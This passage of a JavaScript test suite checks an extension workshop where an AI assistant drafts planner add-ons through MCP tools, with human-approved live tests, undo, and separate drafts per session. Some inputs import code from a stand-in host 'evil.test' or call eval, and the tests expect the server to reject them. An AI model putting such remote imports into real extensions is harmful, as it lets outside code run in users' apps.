      assert.equal(pw, 390); assert.ok(ph <= 844, `phone shot ${ph} high`)
      const [dw, dh] = size(imgs[1].data)
      assert.equal(dw, 1280); assert.ok(dh <= 900)
      // with steps and no screenshots asked for: the text only
      const quiet = await mcpTool(tok, 'preview_draft', { steps: [{ click: '#up' }] })
      assert.equal(quiet.content.filter((x) => x.type === 'image').length, 0)

      // the step tools: choose in a select, text= prefers what you can act on, a picture mid-way, icons out of the text
      const FORM = `export default { sdk: 1, title: 'Form', pages: [{ title: 'Form', mount(el) {
        el.innerHTML = '<label>Go</label><span class="lc-icon">close</span><select id="s"><option value="a">Apple</option><option value="b">Banana</option></select><button id="go">Go</button><output id="o">none</output>'
        el.querySelector('#go').onclick = () => { el.querySelector('#o').textContent = 'picked ' + el.querySelector('#s').value }
      } }] }\n`
      await mcpTool(tok, 'write_draft', { code: FORM })
      const f = await mcpTool(tok, 'preview_draft', { name: 'form', steps: [{ select: '#s', value: 'Banana' }, { screenshot: 'before' }, { click: 'text=Go' }, { select: '#s', value: 'Cherry' }] })
      const ft = f.content[0].text
      assert.match(ft, /chose "Banana" in #s[\s\S]*clicked text=Go[\s\S]*no option "Cherry" \(has: Apple, Banana\)/)
      assert.match(ft, /\[Page 1: Form\] Go Apple Banana Go ?picked b/, 'text=Go clicked the button, not the label')
      assert.doesNotMatch(ft, /close/, 'icon names are left out of the text')
      assert.equal(f.content.filter((x) => x.type === 'image').length, 1, 'the mid-way picture it asked for (no final one with steps)')
      const many = await mcpTool(tok, 'preview_draft', { name: 'form', screenshots: false, steps: Array.from({ length: 85 }, () => ({ wait: 1 })) })
      assert.match(many.content[0].text, /only the first 80 of 85 steps run/)

      // several files and a curated library, run for real in the browser
      const split = await mcpTool(tok, 'write_draft', { files: {
        'index.js': "import { pct } from './fmt.js'\nexport default { sdk: 1, title: 'Split', pages: [{ title: 'Split', mount(el) { el.innerHTML = '<div class=\"lc-card\">' + pct(0.25) + '</div>' } }] }\n",
        'fmt.js': "import * as d3 from 'lc:d3'\nexport const pct = (x) => 'Share ' + d3.format('.0%')(x)\n",
      } })
      assert.equal(split.isError, undefined, split.content[0].text)
      assert.match(split.content[0].text, /\[Page 1: Split\] Share 25%/)
      const boom = await mcpTool(tok, 'write_draft', { code: "export default { sdk: 1, title: 'Boom', pages: [{ title: 'Boom', mount() { throw new Error('kaboom') } }] }\n" })
      assert.equal(boom.isError, true)
      assert.match(boom.content[0].text, /HAS ERRORS[\s\S]*kaboom/)
    } finally { base = saveBase }
  } finally {
    app2?.close(); s2?.close(); chrome.kill()
  }
})

test('live test: the draft runs on the real planner only after the trusted page, only its current version, with undo', async () => {
  const ivy = client(); const joe = client()
  for (const [c, e] of [[ivy, 'dev-ivy'], [joe, 'dev-joe']]) await c('POST', '/api/auth/signup', { email: `${e}@x.test`, password: 'pw-dev-12345' }, { 'X-Forwarded-For': '10.7.7.7' })
  assert.equal((await ivy('PUT', '/api/state', { state: { schemaVersion: 2, todos: [{ id: 'T-101', title: 'Before' }], timeBlocks: [], deadlines: [], plans: [] }, baseVersion: 0 })).status, 200)
  const tok = await mcpToken(ivy)
  assert.match((await ivy('GET', '/trust?do=dev-test', undefined, NAV)).text, /no draft to test/)
  const CODE1 = "export default { sdk: 1, title: 'Try', pages: [{ title: 'Try', mount(el) { el.textContent = 'one' } }] }\n"
  await mcpTool(tok, 'write_draft', { code: CODE1, name: 'try' })
  assert.deepEqual((await ivy('GET', '/api/workshop/dev')).body, { on: false })
  // Claude can only ask: without the person's click nothing runs
  const asked = await mcpTool(tok, 'live_test', { on: true })
  assert.match(asked.content[0].text, /\/trust\?do=dev-test/)
  assert.deepEqual((await ivy('GET', '/api/workshop/dev')).body, { on: false })
  const page = await ivy('GET', '/trust?do=dev-test', undefined, NAV)
  assert.match(page.text, /can change while it runs[\s\S]*60 minutes[\s\S]*Stop and undo/)
  await confirm(ivy, 'do=dev-test')
  const dev = (await ivy('GET', '/api/workshop/dev')).body
  assert.equal(dev.on, true); assert.equal(dev.undo, true); assert.match(dev.pkg, /\/try$/)
  const code = await ivy('GET', `/api/workshop/dev/code/${dev.key}.js`)
  assert.equal(code.status, 200); assert.equal(code.text, CODE1)
  assert.equal(code.headers.get('cache-control'), 'no-store')
  // only the current version, only for this person's browser session
  assert.equal((await joe('GET', `/api/workshop/dev/code/${dev.key}.js`)).status, 404)
  assert.equal((await raw('GET', `/api/workshop/dev/code/${dev.key}.js`, undefined, { Authorization: `Bearer ${tok}` })).status, 401)
  const edited = await mcpTool(tok, 'edit_draft', { old_text: "'one'", new_text: "'two'" })
  assert.match(edited.content[0].text, /Live test on/)
  assert.equal((await ivy('GET', `/api/workshop/dev/code/${dev.key}.js`)).status, 404, 'an old version no longer loads')
  const dev2 = (await ivy('GET', '/api/workshop/dev')).body
  assert.match((await ivy('GET', `/api/workshop/dev/code/${dev2.key}.js`)).text, /'two'/)
  // a version that fails the publishing checks never loads
  await mcpTool(tok, 'write_draft', { code: "export default { sdk: 1, title: 'Try', start() { eval('1') } }\n" })
  const bad = (await ivy('GET', '/api/workshop/dev')).body
  assert.equal((await ivy('GET', `/api/workshop/dev/code/${bad.key}.js`)).status, 409)
  await mcpTool(tok, 'write_draft', { code: CODE1 })

  // the planner changes during the test; Stop and undo puts it back
  const cur = (await ivy('GET', '/api/state')).body
  await ivy('PUT', '/api/state', { state: { ...cur.state, todos: [{ id: 'T-101', title: 'Changed by the draft' }] }, baseVersion: cur.version })
  const stop = await ivy('POST', '/api/workshop/dev/stop', { undo: true })
  assert.equal(stop.body.restored, true)
  assert.equal((await ivy('GET', '/api/state')).body.state.todos[0].title, 'Before')
  assert.deepEqual((await ivy('GET', '/api/workshop/dev')).body, { on: false })
  assert.equal((await ivy('GET', `/api/workshop/dev/code/${dev.key}.js`)).status, 404, 'off: nothing loads')

  // Claude can switch it off itself (never on)
  await confirm(ivy, 'do=dev-test')
  assert.equal((await ivy('GET', '/api/workshop/dev')).body.on, true)
  assert.match((await mcpTool(tok, 'live_test', { on: false })).content[0].text, /Stopped/)
  assert.equal((await ivy('GET', '/api/workshop/dev')).body.on, false)
})

test('open_extension works with no workshop open: the installed version, theirs to edit or a copy', async () => {
  const kim = client(); const lee = client()
  for (const [c, e] of [[kim, 'open-kim'], [lee, 'open-lee']]) await c('POST', '/api/auth/signup', { email: `${e}@x.test`, password: 'pw-open-1234' }, { 'X-Forwarded-For': '10.6.6.6' })
  const pub = await kim('POST', '/api/registry/publish', { name: 'notes', code: CODE.replace("title: 'Habits'", "title: 'Notes'").replaceAll('habits.', 'notes.'), visibility: 'public', manifest: { title: 'Notes' } })
  assert.equal(pub.status, 201, JSON.stringify(pub.body))
  const kt = await mcpToken(kim)
  const mine = await mcpTool(kt, 'open_extension', { name: pub.body.name })
  assert.equal(mine.isError, undefined, mine.content[0].text)
  assert.match(mine.content[0].text, /Editing their extension[\s\S]*Files: index\.js \(/)
  assert.doesNotMatch(mine.content[0].text, /notes\.Habit/, 'a summary, not the code')
  const lt = await mcpTool(await mcpToken(lee), 'open_extension', { name: pub.body.name })
  assert.match(lt.content[0].text, /Their own copy of/)
})

test('an extension in several files: published, hashed and served together; library imports point at /vendor/', async () => {
  const ola = client()
  await ola('POST', '/api/auth/signup', { email: 'files-ola@x.test', password: 'pw-files-1234' }, { 'X-Forwarded-For': '10.5.5.5' })
  const files = {
    'index.js': "import { label } from './lib/label.js'\nimport * as d3 from 'lc:d3'\nexport default { sdk: 1, title: 'Split', pages: [{ title: 'Split', mount(el) { el.textContent = label(d3.format('.0%')(0.5)) } }] }\n",
    'lib/label.js': 'export const label = (x) => `Half: ${x}`\n',
  }
  const pub = await ola('POST', '/api/registry/publish', { name: 'split', files, visibility: 'public', manifest: { title: 'Split' } })
  assert.equal(pub.status, 201, JSON.stringify(pub.body))
  const { filesHash } = await import('../server/registry.mjs')
  assert.equal(pub.body.hash, filesHash(pub.body.name, files), 'one hash over every file')
  const entry = await ola('GET', `/api/registry/code/${pub.body.hash}/index.js`)
  assert.equal(entry.status, 200)
  assert.match(entry.text, /from "\/vendor\/d3\.js"/, 'the console gets the library from this server')
  assert.match(entry.text, /from '\.\/lib\/label\.js'/, 'relative imports stay relative (they resolve next to it)')
  assert.match((await ola('GET', `/api/registry/code/${pub.body.hash}/index.js?raw=1`)).text, /from 'lc:d3'/, 'raw: exactly as published')
  assert.match((await ola('GET', `/api/registry/code/${pub.body.hash}/lib/label.js`)).text, /Half/)
  assert.equal((await ola('GET', `/api/registry/code/${pub.body.hash}/nope.js`)).status, 404)
  assert.deepEqual((await ola('GET', `/api/registry/files/${pub.body.hash}`)).body.files, files)
  // installed: the console is told every address it will load, so it can fetch them all at once
  assert.equal((await confirm(ola, `do=install&pkg=${pub.body.name}&hash=${pub.body.hash}`)).status, 303)
  const mine = (await ola('GET', '/api/plugins/installed')).body.plugins.find((p) => p.hash === pub.body.hash)
  assert.deepEqual(mine.preload, [`/api/registry/code/${pub.body.hash}/index.js`, `/api/registry/code/${pub.body.hash}/lib/label.js`, '/vendor/d3.js'])
  assert.deepEqual((await raw('GET', `/api/registry/public/versions/${pub.body.hash}`)).text && JSON.parse((await raw('GET', `/api/registry/public/versions/${pub.body.hash}`)).text).files.sort(), ['index.js', 'lib/label.js'])
  // a one-file version keeps its old hash and address
  const one = await ola('POST', '/api/registry/publish', { name: 'one', code: "export default { sdk: 1, title: 'One' }\n", manifest: {} })
  assert.match((await ola('GET', `/api/registry/code/${one.body.hash}.js`)).text, /One/)
  // nothing from elsewhere, and imports must be its own files
  const evil = await ola('POST', '/api/registry/publish', { name: 'evil', files: { 'index.js': "import 'https://evil.test/x.js'\nexport default { sdk: 1 }\n" }, manifest: {} })
  assert.equal(evil.status, 422)
  const missing = await ola('POST', '/api/registry/publish', { name: 'gap', files: { 'index.js': "import './gone.js'\nexport default { sdk: 1 }\n" }, manifest: {} })
  assert.equal(missing.status, 422)
})

test('workshop drafts in several files, saved in the database: a restart keeps them', async () => {
  const pam = client()
  await pam('POST', '/api/auth/signup', { email: 'files-pam@x.test', password: 'pw-files-1234' }, { 'X-Forwarded-For': '10.5.5.6' })
  const tok = await mcpToken(pam)
  const w = await mcpTool(tok, 'write_draft', { name: 'parts', files: { 'index.js': "import { n } from './n.js'\nexport default { sdk: 1, title: 'Parts', pages: [{ title: 'P', mount(el) { el.textContent = n } }] }\n", 'n.js': 'export const n = 1\n' } })
  assert.equal(w.isError, undefined, w.content[0].text)
  assert.equal((await mcpTool(tok, 'write_file', { path: 'm.js', code: 'export const m = 2\n' })).isError, undefined)
  assert.equal((await mcpTool(tok, 'edit_draft', { file: 'n.js', old_text: 'n = 1', new_text: 'n = 3' })).isError, undefined)
  assert.equal((await mcpTool(tok, 'edit_draft', { file: 'nope.js', old_text: 'a', new_text: 'b' })).isError, true)
  assert.equal((await mcpTool(tok, 'delete_file', { path: 'index.js' })).isError, true, 'the entry stays')
  assert.equal((await mcpTool(tok, 'delete_file', { path: 'm.js' })).isError, undefined)
  const bad = await mcpTool(tok, 'write_file', { path: 'n.js', code: "import x from 'https://evil.test/x.js'\nexport const n = x\n" })
  assert.equal(bad.isError, true)
  assert.match(bad.content[0].text, /only its own files/)
  await mcpTool(tok, 'write_file', { path: 'n.js', code: 'export const n = 3\n' })
  const summary = (await mcpTool(tok, 'read_draft')).content[0].text
  assert.match(summary, /Files: index\.js \([\d.]+ (B|KB)\), n\.js \(19 B\)/)
  assert.doesNotMatch(summary, /export const n/, 'the summary leaves the code out')
  assert.match((await mcpTool(tok, 'read_draft', { file: 'n.js' })).content[0].text, /--- n\.js ---\nexport const n = 3\n$/)
  assert.equal((await mcpTool(tok, 'read_draft', { file: 'nope.js' })).isError, true)
  const read = (await mcpTool(tok, 'read_draft', { files: true })).content[0].text
  assert.match(read, /--- index\.js ---[\s\S]*--- n\.js ---\nexport const n = 3/)
  assert.doesNotMatch(read, /m\.js/)

  // a fresh room (as after a restart or deploy) loads the saved draft
  await new Promise((r) => setTimeout(r, 200)) // saving runs in the background
  const { createWorkshopLive } = await import('../server/workshop-live.mjs')
  const me = (await pam('GET', '/api/auth/me')).body
  const fresh = createWorkshopLive({ db: conn.db })
  await fresh.ensure(me.user?.id ?? me.id)
  const d = fresh.draft(me.user?.id ?? me.id)
  assert.deepEqual(Object.keys(d.files).sort(), ['index.js', 'n.js'])
  assert.equal(d.files['n.js'], 'export const n = 3\n')
  assert.equal(d.slug, 'parts')
  fresh.close()
})

test('publisher name: change it in Settings; your extensions move with it, with new hashes, unless others depend on the old one', async () => {
  const frank = client()
  await frank('POST', '/api/auth/signup', { email: 'frank.real-name@x.test', password: 'pw-frank-12345' })
  const code = CODE.replace("title: 'Habits'", "title: 'Budget'")
  assert.equal((await frank('POST', '/api/registry/publish', { name: 'budget', code })).body.name, 'frank-real-name/budget', 'from the email at first')
  await frank('POST', '/api/registry/publish', { name: 'budget', code: code + '\n// 2' })
  assert.equal((await frank('POST', '/api/registry/handle', { handle: 'alice' })).status, 409, 'taken')
  const r = await frank('POST', '/api/registry/handle', { handle: 'fr-coding' })
  assert.equal(r.status, 200)
  assert.equal(r.body.user.handle, 'fr-coding', 'the account says the new name at once')
  assert.equal((await frank('GET', '/api/auth/me')).body.user.handle, 'fr-coding')
  const mine = (await conn.pool.query(`select v.hash, v.package_name, v.version, v.code from plugin_versions v join plugin_packages p on p.name = v.package_name join users u on u.id = p.owner_id where u.handle = 'fr-coding' order by v.version`)).rows
  assert.deepEqual(mine.map((v) => `${v.package_name}@${v.version}`), ['fr-coding/budget@0.1.0', 'fr-coding/budget@0.1.1'])
  for (const v of mine) assert.equal(v.hash, crypto.createHash('sha256').update(`fr-coding/budget\n${v.code}`).digest('hex'), 'hashed under the new name')
  assert.equal((await conn.pool.query(`select count(*)::int n from plugin_packages where name like 'frank-real-name/%'`)).rows[0].n, 0, 'the old name is gone')
  assert.match((await frank('GET', `/api/registry/code/${mine[0].hash}.js`)).text, /export default/, 'loads under its new hash')
  assert.equal((await frank('POST', '/api/registry/publish', { name: 'budget', code: code + '\n// 3' })).body.name, 'fr-coding/budget', 'publishing goes on under the new name')
  // a public extension someone else installed keeps its name, so the publisher name can't change
  const p = await frank('POST', '/api/registry/publish', { name: 'shared', code: CODE.replace("title: 'Habits'", "title: 'Shared'"), visibility: 'public' })
  const [other] = (await conn.pool.query(`select id from users where handle is distinct from 'fr-coding' limit 1`)).rows
  await conn.pool.query('insert into plugin_installs (user_id, package_name, hash) values ($1, $2, $3)', [other.id, p.body.name, p.body.hash])
  const blocked = await frank('POST', '/api/registry/handle', { handle: 'fr-other' })
  assert.equal(blocked.status, 409)
  assert.match(blocked.body.error, /installed fr-coding\/shared/)
})

test('several drafts: two Claude sessions on different extensions never overwrite each other', async () => {
  const sue = client()
  await sue('POST', '/api/auth/signup', { email: 'drafts-sue@x.test', password: 'pw-drafts-1234' }, { 'X-Forwarded-For': '10.5.5.7' })
  const tok = await mcpToken(sue)
  const H = (sid) => ({ 'Content-Type': 'application/json', Authorization: `Bearer ${tok}`, ...(sid ? { 'Mcp-Session-Id': sid } : {}) })
  const session = async () => {
    const r = await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 't', version: '1' } } }), H())
    const sid = r.headers.get('mcp-session-id')
    assert.match(sid, /^[a-f0-9]{32}$/, 'initialize gives a session id')
    return async (name, args = {}) => { const x = JSON.parse((await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name, arguments: args } }), H(sid))).text).result; return { ...x, text: x.content[0].text } }
  }
  const page = (t) => `export default { sdk: 1, title: '${t}', pages: [{ title: '${t}', mount(el) { el.textContent = '${t} one' } }] }\n`
  const a = await session(), b = await session()
  assert.equal((await a('write_draft', { code: page('Papers') })).isError, undefined, 'named after its title')
  assert.equal((await b('write_draft', { code: page('Money'), name: 'money' })).isError, undefined)
  // each session edits its own draft without naming it
  assert.equal((await a('edit_draft', { old_text: 'Papers one', new_text: 'Papers two' })).isError, undefined)
  assert.equal((await b('edit_draft', { old_text: 'Money one', new_text: 'Money two' })).isError, undefined)
  assert.match((await a('read_draft', { files: true })).text, /A new extension called papers[\s\S]*Other drafts: money[\s\S]*Papers two/)
  assert.match((await b('read_draft', { file: 'index.js' })).text, /called money[\s\S]*Money two/)
  assert.match((await a('read_draft', { name: 'money', files: true })).text, /Money two/, 'by name')
  const drafts = (await a('list_drafts')).text
  assert.match(drafts, /- money: changed just now by Claude/)
  assert.match(drafts, /- papers: changed just now by Claude · yours in this session/)
  // a new session that hasn't picked one is asked which, never given someone else's
  const c = await session()
  const asked = await c('edit_draft', { old_text: 'two', new_text: 'three' })
  assert.equal(asked.isError, true)
  assert.match(asked.text, /several drafts \((money, papers|papers, money)\): say which/)

  // the workshop page lists them, switches, renames and discards
  const listed = await sue('POST', '/api/workshop/live/select', { slug: 'papers' })
  assert.equal(listed.status, 200)
  assert.deepEqual(listed.body.drafts.map((d) => d.slug).sort(), ['money', 'papers'])
  assert.match(listed.body.draft.files['index.js'], /Papers two/)
  const renamed = await sue('POST', '/api/workshop/live/draft', { code: page('Papers'), slug: 'reading', was: 'papers' })
  assert.equal(renamed.body.slug, 'reading')
  assert.deepEqual((await sue('POST', '/api/workshop/live/select', { slug: 'money' })).body.drafts.map((d) => d.slug).sort(), ['money', 'reading'], 'a rename moves the draft')
  assert.equal((await sue('POST', '/api/workshop/live/select', { slug: 'nope' })).status, 404)

  // after a restart both are still there, and the current one is remembered
  await new Promise((r) => setTimeout(r, 200))
  const { createWorkshopLive } = await import('../server/workshop-live.mjs')
  const me = (await sue('GET', '/api/auth/me')).body
  const fresh = createWorkshopLive({ db: conn.db })
  await fresh.ensure(me.user?.id ?? me.id)
  assert.deepEqual(fresh.drafts(me.user?.id ?? me.id).map((d) => d.slug).sort(), ['money', 'reading'])
  assert.equal(fresh.current(me.user?.id ?? me.id), 'money')
  fresh.close()

  assert.equal((await sue('POST', '/api/workshop/live/discard', { slug: 'reading' })).status, 200)
  assert.deepEqual((await sue('POST', '/api/workshop/live/select', { slug: 'money' })).body.drafts.map((d) => d.slug), ['money'])
  // with one draft left, the session that had the other one is told it's gone, not handed this one
  const gone = await a('edit_draft', { old_text: 'Money two', new_text: 'Mine now' })
  assert.equal(gone.isError, true)
  assert.match(gone.text, /papers isn't there any more[\s\S]*Drafts now: money/)
  assert.match((await b('read_draft', { files: true })).text, /Money two/, "b's draft is untouched")
})

test('two sessions at once: no guessing without a session, one live test holding both drafts, both survive a restart', async () => {
  const una = client()
  await una('POST', '/api/auth/signup', { email: 'two-una@x.test', password: 'pw-two-12345' }, { 'X-Forwarded-For': '10.5.5.8' })
  const tok = await mcpToken(una)
  const H = (sid) => ({ 'Content-Type': 'application/json', Authorization: `Bearer ${tok}`, ...(sid ? { 'Mcp-Session-Id': sid } : {}) })
  const call = async (sid, name, args = {}) => { const x = JSON.parse((await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name, arguments: args } }), H(sid))).text).result; return { ...x, text: x.content[0].text } }
  const session = async () => (await raw('POST', '/mcp', JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 't', version: '1' } } }), H())).headers.get('mcp-session-id')
  const page = (t) => `export default { sdk: 1, title: '${t}', pages: [{ title: '${t}', mount(el) { el.textContent = '${t} one' } }] }\n`
  const a = await session(), b = await session()
  await call(a, 'write_draft', { code: page('Alpha') })
  await call(b, 'write_draft', { code: page('Beta') })

  // a client with no session id is never handed one of several drafts
  const blind = await call(null, 'edit_draft', { old_text: 'one', new_text: 'two' })
  assert.equal(blind.isError, true)
  assert.match(blind.text, /several drafts/)
  assert.equal((await call(null, 'edit_draft', { name: 'beta', old_text: 'Beta one', new_text: 'Beta two' })).isError, undefined, 'by name it may')

  // one live test, two drafts: the second joins with the person's click, keeping the end and the snapshot
  await call(a, 'live_test', { on: true })
  await confirm(una, 'do=dev-test&slug=alpha')
  const one = (await una('GET', '/api/workshop/dev')).body
  assert.deepEqual(one.drafts.map((x) => x.pkg.split('/')[1]), ['alpha'])
  const asked = await call(b, 'live_test', { on: true })
  assert.match(asked.text, /slug=beta/)
  assert.match((await una('GET', '/trust?do=dev-test&slug=beta', undefined, NAV)).text, /joining the live test that's on \(alpha\)[\s\S]*snapshot taken when the test started/)
  await confirm(una, 'do=dev-test&slug=beta')
  const both = (await una('GET', '/api/workshop/dev')).body
  assert.deepEqual(both.drafts.map((x) => x.pkg.split('/')[1]), ['alpha', 'beta'])
  assert.equal(both.until, one.until, 'the same end')
  for (const x of both.drafts) assert.equal((await una('GET', `/api/workshop/dev/code/${x.key}/index.js`)).status, 200)

  // after a restart: the drafts, each session's draft and the live test (same end) are all still there
  await new Promise((r) => setTimeout(r, 200))
  const { createWorkshopLive } = await import('../server/workshop-live.mjs')
  const me = (await una('GET', '/api/auth/me')).body
  const uid = me.user?.id ?? me.id
  const fresh = createWorkshopLive({ db: conn.db })
  await fresh.ensure(uid)
  assert.equal(fresh.sessionSlug(uid, a), 'alpha')
  assert.equal(fresh.sessionSlug(uid, b), 'beta')
  assert.deepEqual(fresh.dev(uid).slugs, ['alpha', 'beta'])
  assert.equal(fresh.dev(uid).until, one.until)
  fresh.close()

  // one session switching its draft off leaves the other's running
  assert.match((await call(b, 'live_test', { on: false })).text, /Took beta out/)
  assert.deepEqual((await una('GET', '/api/workshop/dev')).body.drafts.map((x) => x.pkg.split('/')[1]), ['alpha'])
  assert.match((await call(a, 'live_test', { on: false })).text, /Stopped the live test/)
  assert.equal((await una('GET', '/api/workshop/dev')).body.on, false)
})
